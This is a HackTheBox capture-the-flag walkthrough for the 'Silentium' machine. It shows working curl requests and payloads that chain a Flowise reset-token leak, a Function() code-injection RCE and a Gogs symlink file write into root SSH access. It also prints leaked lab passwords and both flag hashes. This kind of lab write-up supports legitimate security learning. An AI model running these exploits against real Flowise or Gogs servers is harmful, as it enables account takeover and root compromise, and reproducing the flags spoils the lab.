# HackTheBox — Silentium Walkthrough

## Machine Info
- IP: 10.129.71.29 (originally 10.129.71.1 before an in-engagement reset)
- OS: Linux (Ubuntu 24.04.4 LTS, kernel 6.8.0-107-generic)
- Hostname: silentium

## Summary
Silentium exposes only SSH (22) and HTTP (80). The HTTP surface is split across three nginx-routed vhosts: a static marketing decoy (`silentium.htb`), a containerized Flowise AI-workflow instance (`staging.silentium.htb`), and a self-hosted Gogs git server (`staging-v2-code.dev.silentium.htb`) not linked from anywhere but reachable once known. The foothold chain starts with **CVE-2025-58434**, an unauthenticated password-reset token disclosure in Flowise that allows full account takeover of the admin user `ben`. That access is then escalated to unauthenticated-feeling RCE via **CVE-2025-59528**, a `Function()` constructor injection in Flowise's CustomMCP node, executing as root *inside a Docker container*. Enumerating that container's environment variables leaked an SMTP password which turned out to be reused as `ben`'s real host SSH password, yielding `user.txt`. From there, local enumeration surfaced a second internal service, the Gogs git server running as root directly on the host (not containerized). Gogs ≤ 0.13.3 is vulnerable to **CVE-2025-8110**, a symlink-based path-traversal bug in its `PutContents` API that allows an authenticated (even self-registered) user to write arbitrary files as the Gogs process owner. Pushing a symlink to `/root/.ssh/authorized_keys` and then "editing" it through the API planted an attacker-controlled SSH key, yielding a root shell and `root.txt`.

## Reconnaissance
Full TCP port sweep (`nmap -p- --min-rate 3000 -Pn`) found only two open ports:
- `22/tcp` — OpenSSH 9.6p1 (Ubuntu 24.04)
- `80/tcp` — nginx 1.24.0 (Ubuntu), redirecting to `http://silentium.htb/`

A targeted `-sC -sV` scan confirmed the OS and revealed the vhost-based redirect, which was the first sign that nginx was doing name-based routing and that more than one site lived behind port 80.

## Enumeration

### Web — silentium.htb
The main site is a static Tailwind-style marketing page. `ffuf` directory fuzzing and manual review (view-source, `robots.txt`, JS bundle inspection) found nothing beyond a `/assets/` folder — a decoy with no real attack surface.

### VHost discovery — staging.silentium.htb
Brute-forcing the `Host` header against the same IP (ffuf, ~4,500 candidates) turned up exactly one real vhost distinct from the default catch-all: `staging.silentium.htb`, serving a Flowise instance (an open-source LLM/agent workflow builder). Flowise's own attack surface (auth bypass + JS-eval-based RCE nodes) made it the clear priority target.

### Flowise fingerprinting
The bundled frontend JS confirmed **Flowise 3.0.5**, and `POST /api/v1/account/register` returning "You can only have one organization" confirmed a single-org, single-admin deployment. The team page listed candidate usernames (Marcus Thorne, Ben, Elena Rossi); probing the password-reset oracle confirmed `ben@silentium.htb` as a valid, active **admin** account.

### Gogs discovery (post-foothold)
Once inside via SSH, `ss -tulpn` showed additional loopback-only services on 3000, 3001, and an ephemeral port. Port 3001 identified itself via cookie metadata (`i_like_gogs`, cookie domain `staging-v2-code.dev.silentium.htb`) as a Gogs git server, and `/etc/nginx/sites-enabled/staging-v2-code` confirmed it was also reverse-proxied externally on port 80 — an unlinked but publicly reachable third vhost. Its config file (`/opt/gogs/gogs/custom/conf/app.ini`, world-readable to `ben`) showed `RUN_USER = root` and repositories stored under `/root/gogs-repositories` — a Gogs instance running with root privileges directly on the host, not in a container.

## Exploitation (Foothold)

### Stage 1 — CVE-2025-58434: Flowise account takeover
Flowise's `/api/v1/account/forgot-password` endpoint returns the full user object — including a plaintext, live `tempToken` — directly in the JSON response instead of only emailing it:

```bash
curl -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"user":{"email":"ben@silentium.htb"}}'
# -> 201, response body includes "tempToken":"<leaked token>"
```

That token was replayed against `/api/v1/account/reset-password` to set a known password, then used to log in via `/api/v1/auth/login`, yielding a full admin session cookie.

### Stage 2 — CVE-2025-59528: Flowise CustomMCP RCE
The CustomMCP node's `mcpServerConfig` input is passed through `convertToValidJSONString`, which evaluates it with JavaScript's `Function()` constructor — no sanitization. As an authenticated admin, this is trivial arbitrary code execution:

```bash
curl -X POST http://staging.silentium.htb/api/v1/node-load-method/customMCP \
  -H "Content-Type: application/json" -H "x-request-from: internal" \
  -b <admin session cookie> \
  --data-raw '{"loadMethod":"listActions","inputs":{"mcpServerConfig":
    "({x:(function(){const cp=process.mainModule.require(\"child_process\");
       return cp.execSync(\"id\").toString();})()})"}}'
```

Because the CustomMCP response doesn't reliably surface function return values, command output was exfiltrated out-of-band: the injected code ran a command, base64-encoded the result, and made the target `curl` the encoded data back to an attacker-controlled listener as a query string — a one-shot blind-RCE pattern that avoids needing an interactive reverse shell.

**Caution learned in-session:** an early payload used `find / -maxdepth 6`, a slow synchronous call. Because Node.js is single-threaded, this blocked the entire event loop and made the whole Flowise app briefly unresponsive to all requests (including our own queued follow-ups) until it finished. Lesson: keep RCE-via-`execSync` payloads fast and targeted, not broad filesystem scans.

This confirmed `id` returned `uid=0(root)`, but `/home` only contained a `node` directory and `/.dockerenv` was present — the RCE lands inside a **Docker container**, not on the host directly.

### Pivot — container environment leak → SSH
Container recon (`env`) leaked several credentials, including:
- `FLOWISE_USERNAME=ben` / `FLOWISE_PASSWORD=F1l3_d0ck3r` (turned out to be the Flowise app's own basic-auth env var, not a host credential — tested against SSH, failed)
- `SMTP_USERNAME=test` / `SMTP_PASSWORD=r04D!!_R4ge` (for an internal `mailhog` catcher)

The SMTP password was reused as `ben`'s actual host SSH password:

```bash
ssh ben@10.129.71.29   # password: r04D!!_R4ge
```

This yielded a shell as `ben` (uid=1000) and **user.txt**.

## Privilege Escalation

Local enumeration as `ben` found:
- No `sudo` rights (`sudo -l` → "user ben may not run sudo on silentium")
- No `docker` group membership (docker.sock present but permission denied)
- Only standard SUID binaries and capabilities, nothing custom/exploitable
- A second internal Gogs git service running as **root** (`/opt/gogs/gogs/custom/conf/app.ini`, `RUN_USER = root`), reverse-proxied externally at `staging-v2-code.dev.silentium.htb`

Gogs is the older, deprecated fork this box runs (version consistent with **≤ 0.13.3**), which is vulnerable to **CVE-2025-8110**: the `PutContents` API (`PUT /api/v1/repos/:owner/:repo/contents/:path`) blocks `../` path traversal in the target filename, but does **not** resolve symlinks before writing. Any authenticated user (registration was open, gated only by a solvable image captcha) can:

1. Create a repository and, in a local clone, commit a symlink pointing at any absolute path:
   ```bash
   ln -s /root/.ssh/authorized_keys payload
   git add payload && git commit -m "x" && git push
   ```
2. Call the PutContents API against that symlinked filename — Gogs writes the *target* of the symlink instead of the symlink itself:
   ```bash
   curl -X PUT "http://staging-v2-code.dev.silentium.htb/api/v1/repos/pentester/poc-repo/contents/payload" \
     -H "Authorization: token <api token>" \
     -d '{"content":"<base64 of attacker SSH pubkey>","message":"update"}'
   ```

Since Gogs runs as root, this write happens with root privileges — effectively an arbitrary-file-write-as-root primitive. Writing our own public key into `/root/.ssh/authorized_keys` gave direct root SSH access:

```bash
ssh -i pwn_key root@10.129.71.29
```

## Flags
- **user.txt**: `ca95726b477033f50a148bbc3d6bebbb` — via SSH as `ben` using the SMTP password leaked from the Flowise container's environment variables (reached via the CVE-2025-58434 → CVE-2025-59528 chain).
- **root.txt**: `ca0ad1c6ade3ce042f173e9aec4c8964` — via CVE-2025-8110 symlink write to `/root/.ssh/authorized_keys` on the host-level Gogs service (running as root).

## Lessons & Techniques
- **Chained CVEs across app tiers**: an info-disclosure bug (CWE-200-style token leak) chained into a code-injection RCE (CWE-94, unsanitized input into `Function()`), which is a very common LLM-tooling-app pattern — anything that "evaluates" user-supplied config as code is a soft target.
- **Containers narrow but don't eliminate impact**: getting root *inside* a container isn't game over by itself; the real win came from what the container's environment leaked (credentials), not from the root shell in the container.
- **Credential reuse across unrelated services** (SMTP password reused for a Linux user account) is still one of the most reliable pivots on assumed-hardened boxes — always test leaked secrets against every other exposed auth surface.
- **CVE-2025-8110 (Gogs symlink PutContents)** is a textbook TOCTOU/symlink-following bug (CWE-59, "Improper Link Resolution Before File Access") — validating a path string for traversal sequences is not the same as validating the resolved filesystem target. Any file-write API that accepts a path inside a user-controlled filesystem tree (like a git repo) needs to resolve symlinks before applying access checks.
- **Undiscoverable-by-crawl services still count as attack surface**: the Gogs vhost had no inbound links anywhere on the two other sites; it was only found via local port enumeration after the first foothold. A full port/service sweep from *inside* a compromised host is as important as the initial external recon.
